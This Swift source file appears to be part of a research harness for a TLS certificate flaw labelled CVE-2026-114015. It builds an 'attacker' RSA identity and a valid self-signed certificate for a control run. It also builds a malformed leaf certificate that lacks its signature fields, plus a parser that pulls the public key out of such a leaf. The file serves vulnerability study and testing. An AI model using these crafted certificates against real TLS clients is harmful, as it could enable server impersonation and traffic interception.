import Foundation
import Security
import CryptoKit

// MARK: - Minimal DER writer

enum DER {
    static func length(_ n: Int) -> Data {
        if n < 0x80 { return Data([UInt8(n)]) }
        var bytes: [UInt8] = []
        var v = n
        while v > 0 {
            bytes.insert(UInt8(v & 0xff), at: 0)
            v >>= 8
        }
        return Data([0x80 | UInt8(bytes.count)] + bytes)
    }

    static func tlv(_ tag: UInt8, _ content: Data) -> Data {
        var out = Data([tag])
        out.append(length(content.count))
        out.append(content)
        return out
    }

    static func seq(_ content: Data) -> Data { tlv(0x30, content) }
    static func seq(_ items: [Data]) -> Data { seq(items.reduce(into: Data()) { $0.append($1) }) }
    static func set(_ items: [Data]) -> Data { tlv(0x31, items.reduce(into: Data()) { $0.append($1) }) }

    static func integer(_ value: Int) -> Data {
        var v = value
        var bytes: [UInt8] = []
        if v == 0 { bytes = [0] }
        while v > 0 {
            bytes.insert(UInt8(v & 0xff), at: 0)
            v >>= 8
        }
        if let first = bytes.first, first & 0x80 != 0 { bytes.insert(0, at: 0) }
        return tlv(0x02, Data(bytes))
    }

    static func integer(_ data: Data) -> Data { tlv(0x02, data) }

    static func utf8(_ s: String) -> Data { tlv(0x0c, Data(s.utf8)) }
    static func null() -> Data { Data([0x05, 0x00]) }
    static func boolean(_ b: Bool) -> Data { Data([0x01, 0x01, b ? 0xff : 0x00]) }
    static func octetString(_ d: Data) -> Data { tlv(0x04, d) }
    static func bitString(_ d: Data) -> Data { tlv(0x03, Data([0x00]) + d) }

    static func oid(_ dotted: String) -> Data {
        let parts = dotted.split(separator: ".").compactMap { Int($0) }
        guard parts.count >= 2 else { return tlv(0x06, Data()) }
        var out: [UInt8] = [UInt8(parts[0] * 40 + parts[1])]
        for p in parts.dropFirst(2) {
            var n = p
            var stack: [UInt8] = [UInt8(n & 0x7f)]
            n >>= 7
            while n > 0 {
                stack.insert(UInt8((n & 0x7f) | 0x80), at: 0)
                n >>= 7
            }
            out.append(contentsOf: stack)
        }
        return tlv(0x06, Data(out))
    }
}

// MARK: - OIDs used by the certificate builder

private enum OID {
    static let commonName = "2.5.4.3"
    static let organization = "2.5.4.10"
    static let sha256WithRSA = "1.2.840.113549.1.1.11"
    static let rsaEncryption = "1.2.840.113549.1.1.1"
    static let basicConstraints = "2.5.29.19"
    static let keyUsage = "2.5.29.15"
    static let extKeyUsage = "2.5.29.37"
    static let serverAuth = "1.3.6.1.5.5.7.3.1"
}

// MARK: - Attacker identity

/// The attacker key pair plus both the full self-signed certificate (used for
/// the control run) and the malformed leaf: `SEQUENCE { TBSCertificate }`,
/// i.e. the outer signatureAlgorithm and signatureValue have been removed.
final class AttackerIdentity {
    let privateKey: SecKey
    let publicKeyDER: Data          // PKCS#1 RSAPublicKey
    let spki: Data                  // SubjectPublicKeyInfo
    let tbs: Data                   // TBSCertificate (full TLV)
    let leafDER: Data               // malformed leaf (or full cert in control mode)
    let fullDER: Data               // a completely valid self-signed certificate
    let isControl: Bool

    /// SHA-256 prefix of the SPKI, used in the UI/selftest.
    var spkiFingerprintPrefix: String {
        let digest = SHA256.hash(data: spki)
        return digest.map { String(format: "%02x", $0) }.prefix(16).joined()
    }

    var publicKeySummary: String { "RSA-2048" }

    init(privateKey: SecKey, publicKeyDER: Data, spki: Data, tbs: Data,
         leafDER: Data, fullDER: Data, isControl: Bool) {
        self.privateKey = privateKey
        self.publicKeyDER = publicKeyDER
        self.spki = spki
        self.tbs = tbs
        self.leafDER = leafDER
        self.fullDER = fullDER
        self.isControl = isControl
    }
}

enum AttackerIdentityGenerator {
    static let commonName = "CVE-2026-114015 attacker"

    enum IdentityError: LocalizedError {
        case keyGenerationFailed(String)
        case signatureFailed(String)
        case invalidCertificate

        var errorDescription: String? {
            switch self {
            case .keyGenerationFailed(let reason): return "生成 RSA 密钥失败：\(reason)"
            case .signatureFailed(let reason): return "生成自签证书失败：\(reason)"
            case .invalidCertificate: return "自签证书构造无效"
            }
        }
    }

    static func generate(control: Bool) throws -> AttackerIdentity {
        let attrs: [CFString: Any] = [
            kSecAttrKeyType: kSecAttrKeyTypeRSA,
            kSecAttrKeySizeInBits: 2048
        ]
        var error: Unmanaged<CFError>?
        guard let privateKey = SecKeyCreateRandomKey(attrs as CFDictionary, &error) else {
            throw IdentityError.keyGenerationFailed(error?.takeRetainedValue().localizedDescription ?? "SecKeyCreateRandomKey")
        }
        guard let publicKey = SecKeyCopyPublicKey(privateKey) else {
            throw IdentityError.keyGenerationFailed("SecKeyCopyPublicKey")
        }
        guard let publicData = SecKeyCopyExternalRepresentation(publicKey, &error) as Data? else {
            throw IdentityError.keyGenerationFailed(error?.takeRetainedValue().localizedDescription ?? "SecKeyCopyExternalRepresentation")
        }

        let spki = DER.seq([
            DER.seq([DER.oid(OID.rsaEncryption), DER.null()]),
            DER.bitString(publicData)
        ])

        let name = DER.seq([
            DER.set([DER.seq([DER.oid(OID.commonName), DER.utf8(commonName)])]),
            DER.set([DER.seq([DER.oid(OID.organization), DER.utf8("CVE-2026-114015 study")])])
        ])

        let now = Date()
        let notBefore = now.addingTimeInterval(-3600)
        let notAfter = now.addingTimeInterval(365 * 24 * 3600)
        let validity = DER.seq([utcTime(notBefore), utcTime(notAfter)])

        let algId = DER.seq([DER.oid(OID.sha256WithRSA), DER.null()])

        let extensions: Data = {
            let basic = extensionE(oid: OID.basicConstraints, critical: true, value: DER.seq(Data()))
            // digitalSignature(0) | keyEncipherment(2) -> 0b1010_0000
            let usage = extensionE(oid: OID.keyUsage, critical: true, value: DER.bitString(Data([0xa0])))
            let eku = extensionE(oid: OID.extKeyUsage, critical: false,
                                 value: DER.seq([DER.oid(OID.serverAuth)]))
            return DER.tlv(0xA3, DER.seq([basic, usage, eku]))
        }()

        let version: Data = DER.tlv(0xA0, DER.integer(2)) // v3
        let tbs = DER.seq([version, DER.integer(1), algId, name, validity, name, spki, extensions].reduce(into: Data()) { $0.append($1) })

        guard let signature = SecKeyCreateSignature(
            privateKey,
            .rsaSignatureMessagePKCS1v15SHA256,
            tbs as CFData,
            &error
        ) as Data? else {
            throw IdentityError.signatureFailed(error?.takeRetainedValue().localizedDescription ?? "SecKeyCreateSignature")
        }

        let full = DER.seq([
            tbs,
            algId,
            DER.bitString(signature)
        ])

        let leaf = control ? full : DER.seq(tbs)

        return AttackerIdentity(
            privateKey: privateKey,
            publicKeyDER: publicData,
            spki: spki,
            tbs: tbs,
            leafDER: leaf,
            fullDER: full,
            isControl: control
        )
    }

    private static func extensionE(oid: String, critical: Bool, value: Data) -> Data {
        var inner: [Data] = [DER.oid(oid)]
        if critical { inner.append(DER.boolean(true)) }
        inner.append(DER.octetString(value))
        return DER.seq(inner.reduce(into: Data()) { $0.append($1) })
    }

    private static func utcTime(_ date: Date) -> Data {
        let formatter = DateFormatter()
        formatter.locale = Locale(identifier: "en_US_POSIX")
        formatter.timeZone = TimeZone(identifier: "UTC")
        formatter.dateFormat = "yyMMddHHmmss'Z'"
        return DER.tlv(0x17, Data(formatter.string(from: date).utf8))
    }
}

// MARK: - Reading back a certificate to extract the SPKI (selftest / summary)

struct SPKIReadResult {
    let spki: Data
    let error: String?
}

enum TBSReader {
    /// Walk a DER value's children, returning each child TLV (full bytes).
    static func children(of data: Data) -> [Data]? {
        var out: [Data] = []
        var i = 0
        while i < data.count {
            guard let (full, next) = readTLV(data, at: i) else { return nil }
            out.append(full)
            i = next
        }
        return out
    }

    /// Returns the full TLV and the index just past it.
    static func readTLV(_ data: Data, at offset: Int) -> (Data, Int)? {
        guard offset + 2 <= data.count else { return nil }
        let tag = data[offset]
        var pos = offset + 1
        let lenByte = data[pos]; pos += 1
        var length = 0
        if lenByte < 0x80 {
            length = Int(lenByte)
        } else {
            let n = Int(lenByte & 0x7f)
            guard n > 0, n <= 4, pos + n <= data.count else { return nil }
            for _ in 0..<n { length = (length << 8) | Int(data[pos]); pos += 1 }
        }
        guard pos + length <= data.count else { return nil }
        let full = data.subdata(in: offset..<(pos + length))
        return (full, pos + length)
    }

    static func content(_ tlv: Data) -> Data {
        guard let (_, next) = readTLV(tlv, at: 0) else { return Data() }
        // re-derive content offset
        let lenByte = tlv[1]
        var pos = 2
        if lenByte >= 0x80 { pos += Int(lenByte & 0x7f) }
        return tlv.subdata(in: pos..<next)
    }

    /// Returns the raw SubjectPublicKeyInfo from a (possibly malformed) X.509
    /// Certificate: SEQUENCE { SEQUENCE tbs ... }. Mirrors the project's
    /// extractSPKI helper and BoringSSL's ssl_cert_skip_to_spki.
    static func extractSPKI(fromLeaf leaf: Data) -> SPKIReadResult {
        guard let (outer, _) = readTLV(leaf, at: 0), outer.first == 0x30 else {
            return SPKIReadResult(spki: Data(), error: "certificate is not a SEQUENCE")
        }
        let outerContent = content(outer)
        guard let (tbs, _) = readTLV(outerContent, at: 0), tbs.first == 0x30 else {
            return SPKIReadResult(spki: Data(), error: "TBSCertificate is not a SEQUENCE")
        }
        guard let fields = children(of: content(tbs)) else {
            return SPKIReadResult(spki: Data(), error: "cannot walk TBSCertificate fields")
        }
        var idx = 0
        if let first = fields.first, first.first == 0xa0 { idx = 1 }
        guard fields.count >= idx + 6 else {
            return SPKIReadResult(spki: Data(), error: "TBSCertificate has too few fields")
        }
        return SPKIReadResult(spki: fields[idx + 5], error: nil)
    }
}
